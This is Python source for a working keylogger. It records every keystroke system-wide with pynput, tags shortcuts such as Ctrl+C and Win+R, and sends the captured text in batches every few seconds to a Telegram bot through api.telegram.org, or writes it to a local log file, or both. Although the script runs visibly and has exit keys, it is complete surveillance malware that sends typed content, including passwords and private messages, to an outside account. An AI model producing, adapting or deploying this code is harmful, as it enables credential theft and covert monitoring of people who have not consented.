import argparse
import os
import datetime
import re
import threading
import urllib.parse
import urllib.request
from pynput import keyboard

try:
    from dotenv import load_dotenv
    dotenv_path = os.path.join(os.path.dirname(__file__), '.env')
    load_dotenv(dotenv_path)
except ImportError:
    print("python-dotenv is not installed. Please install it using 'pip install python-dotenv' to load environment variables from a .env file.")    


log_text = ""
interval = 5.0
alt_pressed = False
ctrl_pressed = False
shift_pressed = False
win_pressed = False
use_telegram = False
use_file = False

start_time = datetime.datetime.now().strftime("%Y-%m-%d_%H%M%S")
log_directory = os.path.join(os.path.dirname(__file__), 'logs')
os.makedirs(log_directory, exist_ok=True)
log_file_path = os.path.join(log_directory, f'keylog_{start_time}.txt')

TELEGRAM_BOT_TOKEN = os.getenv('TELEGRAM_BOT_TOKEN', "YOUR_TELEGRAM_BOT_TOKEN_HERE")
TELEGRAM_CHAT_ID = os.getenv('TELEGRAM_CHAT_ID', "YOUR_TELEGRAM_CHAT_ID_HERE")

SHORTCUT_LABELS = {
    "c": "Copy detected: Ctrl + C",
    "v": "Paste detected: Ctrl + V",
    "x": "Cut detected: Ctrl + X",
    "a": "Select All detected: Ctrl + A",
    "s": "Save detected: Ctrl + S",
    "r": "Reload detected: Ctrl + R",
    "t": "New Tab shortcut detected: Ctrl + T",
    "w": "Close Tab shortcut detected: Ctrl + W",
    "u": "View source shortcut detected: Ctrl + U",
    "z": "Undo detected: Ctrl + Z",
    "y": "Redo detected: Ctrl + Y",
    "p": "Print detected: Ctrl + P",
    "f": "Find detected: Ctrl + F",
    "n": "New Window/Tab detected: Ctrl + N",
    "d": "Bookmark shortcut detected: Ctrl + D",
    "l": "Address bar shortcut detected: Ctrl + L",
    "i": "Info/Developer Tools detected: Ctrl + Shift + I",
    "e": "Emoji picker detected: Win + .",
    "m": "Minimize window detected: Win + M",
    "o": "Open file detected: Ctrl + O"
}


CONTROL_CHAR_MAP = {
    "\x03": "c", # Ctrl + C
    "\x16": "v", # Ctrl + V
    "\x18": "x", # Ctrl + X
    "\x01": "a", # Ctrl + A
    "\x13": "s", # Ctrl + S
    "\x12": "r", # Ctrl + R
    "\x14": "t", # Ctrl + T
    "\x17": "w", # Ctrl + W
    "\x15": "u", # Ctrl + U
    "\x1a": "z", # Ctrl + Z
    "\x19": "y", # Ctrl + Y
    "\x10": "p", # Ctrl + P
    "\x06": "f", # Ctrl + F
    "\x0e": "n", # Ctrl + N
    "\x04": "d", # Ctrl + D
    "\x0c": "l", # Ctrl + L
    "\x09": "i", # Ctrl + Shift + I
    "\x1b": "e", # Win + .
    "\x0d": "m", # Win + M
    "\x0f": "o"  # Ctrl + O
}

def telegram_enabled():
    return "YOUR_TELEGRAM_BOT_TOKEN_HERE" not in TELEGRAM_BOT_TOKEN and "YOUR_TELEGRAM_CHAT_ID_HERE" not in TELEGRAM_CHAT_ID

def prompt_telegram_credentials():
    global TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID

    while True:
        token = input("Enter your Telegram Bot Token: ").strip()
        if token:
            TELEGRAM_BOT_TOKEN = token
            break
        print("Bot Token cannot be empty. Please try again.")

    while True:
        chat_id = input("Enter your Telegram Chat ID: ").strip()
        if chat_id:
            TELEGRAM_CHAT_ID = chat_id
            break
        print("Chat ID cannot be empty. Please try again.")

def send_telegram_message(message):
    if not telegram_enabled():
        return
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    data = urllib.parse.urlencode({
        "chat_id": TELEGRAM_CHAT_ID,
        "text": message
    }).encode()

    try:
        request = urllib.request.Request(url, data=data)
        with urllib.request.urlopen(request) as response:
            response.read()
    except Exception as e:
        print(f"Failed to send Telegram message: {e}")


def flush_log_to_file():
    global log_text

    if not log_text:
        timer = threading.Timer(interval, flush_log_to_file)
        timer.daemon = True
        timer.start()
        return
    
    message = f"Keylogger batch: \n{log_text.strip()}"
    print(message)

    if use_telegram:
        send_telegram_message(message)

    if use_file:
        try:
            with open(log_file_path, 'a', encoding='utf-8') as log_file:
                log_file.write(message + "\n")
        except Exception as e:
            print(f"Failed to write log file '{log_file_path}': {e}")

    log_text = ""
    timer = threading.Timer(interval, flush_log_to_file)
    timer.daemon = True
    timer.start()


def normalize_key_char(key):
    if hasattr(key, 'char') and key.char is not None:
        char = key.char
        if char in CONTROL_CHAR_MAP:
            return CONTROL_CHAR_MAP[char]
        return char.lower()
    
    if hasattr(key, "vk") and isinstance(key.vk, int):
        # Map letter and digit virtual-key codes directly
        if 65 <= key.vk <= 90:
            return chr(key.vk).lower()
        if 48 <= key.vk <= 57:
            return chr(key.vk)
        vk_map = {
            190: "e",
            77: "m",
            79: "o"
        }
        return vk_map.get(key.vk)

    key_text = str(key)
    if key_text.startswith("'") and key_text.endswith("'"):
        char = key_text[1:-1]
        return CONTROL_CHAR_MAP.get(char, char.lower())
    if key_text.startswith("Key."):
        return key_text.split(".")[1].lower()


    match = re.match(r"Key\.(\w+)", key_text)
    if match:
        char = match.group(1)
        return CONTROL_CHAR_MAP.get(char, char.lower())
    
    match = re.search(r"from_char\((\d+)\)", key_text)
    if match:
        char = match.group(1)
        return CONTROL_CHAR_MAP.get(char, char.lower())
    return None

def get_key_label(key):
    if key in (keyboard.Key.ctrl_l, keyboard.Key.ctrl_r):
        return "[CTRL pressed]"
    if key in (keyboard.Key.alt_l, keyboard.Key.alt_r):
        return "[ALT pressed]"
    if key in (keyboard.Key.shift, keyboard.Key.shift_l, keyboard.Key.shift_r):
        return "[SHIFT pressed]"
    if key in (keyboard.Key.cmd, keyboard.Key.cmd_l, keyboard.Key.cmd_r):
        return "[WIN pressed]"
    if key == keyboard.Key.esc:
        return "[ESC pressed]"
    if key == keyboard.Key.caps_lock:
        return "[CAPS LOCK pressed]"
    if key == keyboard.Key.delete:
        return "[DELETE pressed]"
    if key == keyboard.Key.up:
        return "[ARROW UP]"
    if key == keyboard.Key.down:
        return "[ARROW DOWN]"
    if key == keyboard.Key.left:
        return "[ARROW LEFT]"
    if key == keyboard.Key.right:
        return "[ARROW RIGHT]"
    if key == keyboard.Key.home:
        return "[HOME pressed]"
    if key == keyboard.Key.tab:
        return "[TAB pressed]"
    if key == keyboard.Key.f4:
        return "[F4 pressed]"
    if key == keyboard.Key.f5:
        return "[F5 pressed]"
    if key == keyboard.Key.f12:
        return "[F12 pressed]"
    if key == keyboard.Key.print_screen:
        return "[PRINT SCREEN pressed]"

    normalized = normalize_key_char(key)
    return f"[{normalized}]" if normalized else f"[{str(key)}]"


def get_shortcut_message(key):
    if ctrl_pressed and shift_pressed and key == keyboard.Key.esc:
        return "Task Manager shortcut detected: Ctrl+Shift+Esc"
    if ctrl_pressed and alt_pressed and key == keyboard.Key.delete:
        return "Security options shortcut detected: Ctrl+Alt+Del"
    if alt_pressed and key == keyboard.Key.f4:
        return "Alt+F4 detected: closing window"
    if alt_pressed and key == keyboard.Key.tab:
        return "Alt+Tab detected: switching windows"

    char = normalize_key_char(key)
    if char is None:
        return None

    if win_pressed and char == "r":
        return "Win+R detected: Run dialog opened"
    if win_pressed and char == "d":
        return "Win+D detected: show desktop/restore windows"
    if win_pressed and char == "e":
        return "Win+E detected: open File Explorer"
    if win_pressed and char == "l":
        return "Win+L detected: lock screen"
    if ctrl_pressed and shift_pressed and char == "r":
        return "Refresh shortcut detected: Ctrl+Shift+R"
    if ctrl_pressed and shift_pressed and char == "t":
        return "Reopen closed tab detected: Ctrl+Shift+T"
    if ctrl_pressed and shift_pressed and char == "n":
        return "Incognito/new window detected: Ctrl+Shift+N"
    if ctrl_pressed and shift_pressed and char == "i":
        return "Developer tools shortcut detected: Ctrl+Shift+I"
    if ctrl_pressed and shift_pressed and char == "p":
        return "Print preview shortcut detected: Ctrl+Shift+P"
    if ctrl_pressed and shift_pressed and char == "s":
        return "Save as detected: Ctrl+Shift+S"

    if ctrl_pressed and char in SHORTCUT_LABELS:
        return SHORTCUT_LABELS[char]

    return None


def log_key(key):
    global log_text
    # Printable characters
    if hasattr(key, "char") and key.char is not None:
        normalized = normalize_key_char(key)
        if ctrl_pressed and normalized in SHORTCUT_LABELS:
            return
        if key.char.isprintable():
            log_text += key.char
        return

    # Enter
    if key == keyboard.Key.enter:
        log_text += "\n"
        info = "[ENTER pressed]"
        print(info)
        if use_telegram:
            send_telegram_message(info)
        return

    # Space
    if key == keyboard.Key.space:
        log_text += " "
        return

    # Backspace
    if key == keyboard.Key.backspace:
        # reflect deletion in the stored log
        log_text = log_text[:-1]
        info = "[BACKSPACE pressed]"
        print(info)
        if use_telegram:
            send_telegram_message(info)
        return

    # Ignore modifier keys from the log output
    if key in (
        keyboard.Key.alt, keyboard.Key.alt_l, keyboard.Key.alt_r,
        keyboard.Key.ctrl, keyboard.Key.ctrl_l, keyboard.Key.ctrl_r,
        keyboard.Key.shift, keyboard.Key.shift_l, keyboard.Key.shift_r,
        keyboard.Key.cmd, keyboard.Key.cmd_l, keyboard.Key.cmd_r
    ):
        return

    normalized = normalize_key_char(key)
    if normalized and len(normalized) == 1:
        log_text += normalized
        return

    log_text += get_key_label(key)


def on_press(key):
    global alt_pressed, ctrl_pressed, shift_pressed, win_pressed

    if key in (keyboard.Key.alt, keyboard.Key.alt_l, keyboard.Key.alt_r):
        alt_pressed = True
    if key in (keyboard.Key.ctrl, keyboard.Key.ctrl_l, keyboard.Key.ctrl_r):
        ctrl_pressed = True
    if key in (keyboard.Key.shift, keyboard.Key.shift_l, keyboard.Key.shift_r):
        shift_pressed = True
    if key in (keyboard.Key.cmd, keyboard.Key.cmd_l, keyboard.Key.cmd_r):
        win_pressed = True

    shortcut_message = get_shortcut_message(key)
    if shortcut_message:
        print(shortcut_message)
        if use_telegram:
            send_telegram_message(shortcut_message)

    if key in (keyboard.Key.pause, keyboard.Key.scroll_lock):
        print("Exit key detected. Stopping listener and exiting program...")
        return False

    q_pressed = normalize_key_char(key) == 'q'

    if ctrl_pressed and alt_pressed and shift_pressed and q_pressed:
        print("Exit combo detected: Ctrl+Alt+Shift+Q. Stopping listener and exiting program...")
        return False

    log_key(key)


def on_release(key):
    global alt_pressed, ctrl_pressed, shift_pressed, win_pressed

    if key in (keyboard.Key.alt, keyboard.Key.alt_l, keyboard.Key.alt_r):
        alt_pressed = False
    if key in (keyboard.Key.ctrl, keyboard.Key.ctrl_l, keyboard.Key.ctrl_r):
        ctrl_pressed = False
    if key in (keyboard.Key.shift, keyboard.Key.shift_l, keyboard.Key.shift_r):
        shift_pressed = False
    if key in (keyboard.Key.cmd, keyboard.Key.cmd_l, keyboard.Key.cmd_r):
        win_pressed = False


def parse_args():
    parser = argparse.ArgumentParser(description="Keylogger destination selector")
    group = parser.add_mutually_exclusive_group()
    group.add_argument("--telegram", action="store_true", help="send logs to Telegram")
    group.add_argument("--file", action="store_true", help="save logs to file")
    group.add_argument("--both", action="store_true", help="send logs to Telegram and save to file")
    parser.add_argument("--bot-token", help="Telegram bot token")
    parser.add_argument("--chat-id", help="Telegram chat ID")
    return parser.parse_args()


def prompt_destination(args=None):
    global use_telegram, use_file, TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID

    if args:
        if args.bot_token:
            TELEGRAM_BOT_TOKEN = args.bot_token
        if args.chat_id:
            TELEGRAM_CHAT_ID = args.chat_id

        if args.telegram:
            use_telegram, use_file = True, False
        elif args.file:
            use_telegram, use_file = False, True
        elif args.both:
            use_telegram, use_file = True, True

    if not (args and (args.telegram or args.file or args.both)):
        choices = {
            "t": (True, False),
            "f": (False, True),
            "b": (True, True),
        }

        while True:
            answer = input("Save captured keys to [t]elegram, [f]ile, or [b]oth? ").strip().lower()
            if answer in choices:
                use_telegram, use_file = choices[answer]
                break
            print("Please choose: t, f, or b.")

    if use_telegram and not telegram_enabled():
        print("Telegram credentials were not found or are invalid.")
        prompt_telegram_credentials()

    if use_telegram and not telegram_enabled():
        print("Telegram credentials are still missing. Logging to file only.")
        use_telegram = False

    if use_file:
        print(f"Logging to file: {log_file_path}")
    if use_telegram:
        print(f"Sending logs to Telegram chat {TELEGRAM_CHAT_ID}")

    print("To stop the keylogger: press Pause (Break) key, or press Ctrl+Alt+Shift+Q (hold modifiers, then Q).")


if __name__ == "__main__":
    args = parse_args()
    prompt_destination(args)
    flush_log_to_file()
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
    